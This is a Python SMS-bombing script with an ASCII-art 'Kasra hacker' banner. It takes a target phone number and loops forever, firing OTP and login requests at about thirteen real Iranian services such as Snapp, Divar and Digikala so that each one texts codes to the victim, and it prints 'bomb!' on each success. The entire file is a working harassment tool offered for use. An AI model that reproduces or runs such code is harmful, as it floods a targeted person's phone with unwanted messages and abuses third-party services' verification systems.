from cgi import print_directory
from requests import post , get
import time
import os
import sys
import _thread
class colorma:

    CYAN = '\033[96m'
    BLUE = '\033[94m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    BOLD = '\033[1m'
    UNDER = '\033[4m'
    #--- ITS END ---
    END = '\033[0m'
from colorama import Fore
os.system('cls')
print(Fore.GREEN + """
###############
                      #################            #
                   ######################         #
                  #########################      #
                ############################
               ##############################
               ###############################                                ###############################
              ##############################
                              #    ########   #
                 ##        ###        ####   ##
                                      ###   ###
                                    ####   ###
               ####          ##########   ####
               #######################   ####
                 ####################   ####
                  ##################  ####
                    ############      ##
                       ########        ###
                      #########        #####
                    ############      ######
                   ########      #########
                     #####       ########
                       ###       #########
                      ######    ############
                     #######################
                     #   #   ###  #   #   ##
                     ########################
                      ##     ##   ##     ## """)
print ('\nKasra  hacker')
print ('\nKhaLegh-robot  /  Kasra-Hacker ')
print(f" \n          [start sms]{colorma.RED}")
time.sleep(2)

os.system("clear")

print(f"{colorma.BLUE}")
print(f"\n[Kasra-hacker]{colorma.RED}")
time.sleep(0.5)
print(f"\n[KhaLegh-hacker]{colorma.YELLOW}")
time.sleep(0.5)
print("\n[KhaLegh-robot]")
time.sleep(0.5)
print("\n[Kasra-Filtering]")
time.sleep(0.5)
print("\n[V]")
time.sleep(0.5)
print("\n[i]")
time.sleep(0.5)
print("\n[P]")
time.sleep(0.5)
print ("""\..............
            ..,;:ccc,.
          ......```;lxO.
.....````..........,:ld;
           .`;;;:::;,,.x,
      ..```.            0Xxoc:,.  ...
  ....                ,ONkc;,;cokOdc`,.
 .                   OMo           `:ddo.
                    dMc               :OO;
                    0M.                 .:o.
                    ;Wd
                     ;XO,
                       ,d0Odlc;,..
                           ..`,;:cdOOd::,.
                                    .:d;.`:;.
                                       'd,  .`
                                         ;l   ..
                                          .o
                                            c
                                            .`
                                             .""")
print ('\nKhaLegh-robot')
time.sleep(2)
number = input(' \nKasra-hacker~#Enter your Number target  :  ')



##########################################

snapj = {"phone":number}
tapsi1 = {"credential":{"phoneNumber":number,"role":"PASSENGER"}}
divarj = {"phone":number}
emd = "send=1&cellphone="+number
rubj = {"api_version":"3","method":"sendCode","data":{"phone_number":number,"send_type":"SMS"}}
bamad = "cellNumber="+number
ali = {"phoneNumber": number }
hamrah = {"action":"getAppViaSMS","number": number }
arkd = {"mobile":number,"country_code":"IR","provider_code":"RUBIKA"}
digikala = {"phone":number}
sheypoor = {"phone":number}
while True:
    
    r3 = post("https://api.tapsi.cab/api/v2/user",json=tapsi1)
    if r3.status_code == 200:
        print(Fore.GREEN +'  ■  bomb! ' , number)
    else:
        print(Fore.RED +'  □  Eror ! ' , number)
    r4 = post("https://api.divar.ir/v5/auth/authenticate",json=divarj)
    if r4.status_code == 200:
        print(Fore.GREEN +'  ■  bomb!  ' , number)
    else:
        print(Fore.RED +'  □  Eror !' , number)
    r5 = post("https://messengerg2c42.iranlms.ir/",json=rubj)
    if r5.status_code == 200:
        print(Fore.GREEN +'  ■ bomb!  ' , number)
    else:
        print(Fore.RED +'  □ kir shodi' , number)
    r6 = post("https://app.snapp.taxi/api/api-passenger-oauth/v2/otp",json=snapj)
    if r6.status_code == 200:
        print(Fore.GREEN +'  ■ bomb!  ' , number)
    else:
        print(Fore.RED +'  □  Eror!' , number)
    r7 = post("https://web.emtiyaz.app/json/login",data=emd)
    if r7.status_code == 200:
        print(Fore.GREEN +'  ■ bomb!  ' , number)
    else:
        print(Fore.RED +'  □  Eror!' , number)
    r8 = post("https://bama.ir/signin-checkforcellnumber",data=bamad)
    if r8.status_code == 200:
        print(Fore.GREEN +'  ■ bomb!  ' , number)
    else:
        print(Fore.RED +'  □  Eror!' , number)
    r9 = post("https://ws.alibaba.ir/api/v3/account/mobile/otp",json=ali)
    if r9.status_code == 200:
        print(Fore.GREEN +'  ■  bomb!  ' , number)
    else:
        print(Fore.RED +'  □  Eror!' , number)
    r11 = post("https://api.chartex.net/api/v2/user/validate",json=arkd)
    if r11.status_code == 200:
        print(Fore.GREEN +'  ■  bomb!  ' , number)
    else:
        print(Fore.RED +'  □  Eror!' , number)
    r12 = get("https://api.torob.com/a/phone/send-pin/?phone_number="+number)
    if r12.status_code == 200:
        print(Fore.GREEN +'  ■  bomb!  ' , number)
    else:
        print(Fore.RED +'  □  Eror!' , number)
    r13 = get("https://api.binjo.ir/api/panel/get_code/"+number)
    if r13.status_code == 200:
        print(Fore.GREEN +'  ■  bomb!  ' , number)
    else:
        print(Fore.RED +'  □  kir shodi' , number)
    r14 = get("https://core.gap.im/v1/user/add.json?mobile="+number)
    if r14.status_code == 200:
        print(Fore.GREEN +'  ■  bomb!  ' , number)
    else:
        print(Fore.RED +'  □  Eror!' , number)
    r15 = post(f'https://api.snapp.market/mart/v1/user/loginMobileWithNoPass?cellphone=0{number}')
    if r15.status_code == 200:
        print(Fore.GREEN +'  ■  bomb!  ' , number)
    else:
        print(Fore.RED +'  □  Eror!' , number)
    r16 = post("https://www.digikala.com/ajax/users/login-with-otp/send-confirm-code/",json=digikala)
    if r16.status_code == 200:
        print(Fore.GREEN +'  ■  bomb! ' , number)
    else:
        print(Fore.RED +' □  Eror!' , number)
        
